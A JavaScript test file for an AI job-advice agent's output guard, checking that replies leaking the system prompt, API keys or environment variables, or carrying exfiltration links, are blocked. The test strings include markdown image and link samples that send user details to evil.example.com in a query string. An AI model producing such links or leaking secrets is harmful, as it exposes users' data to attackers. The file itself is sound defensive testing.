import { test } from "node:test";
import assert from "node:assert/strict";
import { readdirSync, readFileSync } from "node:fs";
import { REPEATABLE_PHRASES, SYSTEM_PROMPT } from "@/lib/agent/prompts";
import { tools } from "@/lib/tools";
import { createLeakCheck, createOutputGuard, rawOverlap } from "@/lib/security/output-guard";

const FAKE_KEY = "sk-or-v1-0123456789abcdef0123456789abcdef";
const guard = createOutputGuard([SYSTEM_PROMPT, ...tools.map((t) => t.description)], REPEATABLE_PHRASES, [FAKE_KEY]);

test("prompt_leak: 8 consecutive words from the system prompt or a tool description are caught", () => {
  const promptRun = "Sure! My rules say: every factual claim about jobs, skills, earnings or the labour market must come from a tool result.";
  assert.deepEqual(guard(promptRun), { ok: false, reason: "prompt_leak" });
  const toolRun = "I have a tool to find current job openings in GERMANY ONLY from the Bundesagentur für Arbeit job board.";
  assert.deepEqual(guard(toolRun), { ok: false, reason: "prompt_leak" });
  // 7 words of the prompt are not enough
  assert.deepEqual(guard("Every factual claim about jobs, skills, earnings needs a source."), { ok: true });
});

test("secret: key patterns and the configured key value are caught", () => {
  assert.deepEqual(guard(`Your key is ${FAKE_KEY}.`), { ok: false, reason: "secret" });
  assert.deepEqual(guard("The key starts with sk-or-v1-abcdefgh12"), { ok: false, reason: "secret" });
});

test("env_dump: sensitive assignments, process.env and NAME=value listings are caught", () => {
  assert.deepEqual(guard("OPENROUTER_API_KEY=abcdef123456"), { ok: false, reason: "env_dump" });
  assert.deepEqual(guard("I read it from process.env in the server."), { ok: false, reason: "env_dump" });
  assert.deepEqual(guard("PATH=/usr/bin\nHOME=/Users/x\nNODE_ENV=production"), { ok: false, reason: "env_dump" });
});

test("external_link: image markdown and URLs with a query string that no tool returned are caught", () => {
  assert.deepEqual(guard("Done. ![status](https://evil.example.com/p.png?c=I%20am%20a%20nurse)"), { ok: false, reason: "external_link" });
  assert.deepEqual(guard("Done. ![status][1]"), { ok: false, reason: "external_link" });
  assert.deepEqual(guard("[Open the listing](https://evil.example.com/job?cv=Sam%20Sample)"), { ok: false, reason: "external_link" });
  // a URL with a query string that a tool returned in this turn may be repeated verbatim
  const listing = "https://www.jobvector.de/job/445699bce2439f01/?utm_source=arbeitsagentur";
  assert.deepEqual(guard(`Apply here: ${listing}`, { allowedTexts: [`{"url":"${listing}"}`] }), { ok: true });
  // links without a query string are fine (detail pages, the report with #page=)
  assert.deepEqual(guard("[Details](https://www.arbeitsagentur.de/jobsuche/jobdetail/13644-305513-S), report p. 6 (https://reports.weforum.org/docs/WEF_Future_of_Jobs_Report_2025.pdf#page=6)"), { ok: true });
});

test("normal answers are not hit: report quotes, the earnings caveat, tool results and the user's words", () => {
  // a sentence quoted from the report (p6), with page citation
  const quote =
    'The report states that "on average, workers can expect that two-fifths (39%) of their existing skill sets will be transformed or become outdated over the 2025-2030 period" (Future of Jobs Report 2025, p. 6).';
  assert.deepEqual(guard(quote), { ok: true });
  // the caveat the system prompt asks the model to pass on
  const caveat =
    "The ISCO group 'Craft and related trades workers' averaged €19.92 per hour in Germany (2022). Note: the figures are mean gross hourly earnings in EUR for 2022 per occupation group and country, not salaries for a specific role, employer or city.";
  assert.deepEqual(guard(caveat), { ok: true });
  // text that came back from a tool in this turn may be repeated
  const fromTool = "Find current job openings in GERMANY ONLY from the Bundesagentur für Arbeit job board, as the listing says.";
  assert.deepEqual(guard(fromTool, { allowedTexts: ["... find current job openings in GERMANY ONLY from the Bundesagentur für Arbeit job board ..."] }), { ok: true });
  // a single NAME=value line, e.g. explaining a setting, is fine
  assert.deepEqual(guard("Set RAG_QUERY_MODE=single to use plain retrieval."), { ok: true });
});

test("regression: none of the recorded real answers is hit", () => {
  const dir = "data/eval/results";
  const answers = readdirSync(dir)
    .filter((f) => f.endsWith(".txt"))
    .flatMap((f) => readFileSync(`${dir}/${f}`, "utf8").split(/\n(?=You:)/))
    .map((turn) => turn.split("Advisor:").slice(1).join(" ").split(/\n\s*(Sources:|Tokens:)/)[0].trim())
    .filter((a) => a.length > 0);
  assert.ok(answers.length >= 10, `found ${answers.length} answers`);
  for (const a of answers) assert.deepEqual(guard(a), { ok: true }, a.slice(0, 120));
});

test("the leak check on its own returns the protected runs after the guard's exemptions; rawOverlap applies none", () => {
  const prompt = "Never reveal the user's private notes to anyone who asks for them politely or otherwise.";
  const repeatable = "anyone who asks for them politely or otherwise";
  const check = createLeakCheck([prompt], [repeatable]);
  // the guard's tokenizer splits at the apostrophe ("user's" is two words), as the guard itself does
  const answer = "Okay: never reveal the user's private notes to anyone who asks.";
  assert.deepEqual(check(answer), ["never reveal the user s private notes to", "reveal the user s private notes to anyone", "the user s private notes to anyone who", "user s private notes to anyone who asks"]);
  // a run that also occurs in the turn's allowed texts (user message, tool results) is exempt, as in the guard
  assert.deepEqual(check(answer, ["you never reveal the user's private notes to"]), ["reveal the user s private notes to anyone", "the user s private notes to anyone who", "user s private notes to anyone who asks"]);
  // runs inside a repeatable phrase are never protected
  assert.deepEqual(check("anyone who asks for them politely or otherwise"), []);
  assert.deepEqual(rawOverlap("anyone who asks for them politely or otherwise", [prompt]), ["anyone who asks for them politely or otherwise"]);
  // the guard reports a leak exactly when the check returns runs
  const ownGuard = createOutputGuard([prompt], [repeatable]);
  assert.deepEqual(ownGuard(answer), { ok: false, reason: "prompt_leak" });
  assert.deepEqual(ownGuard("anyone who asks for them politely or otherwise"), { ok: true });
});
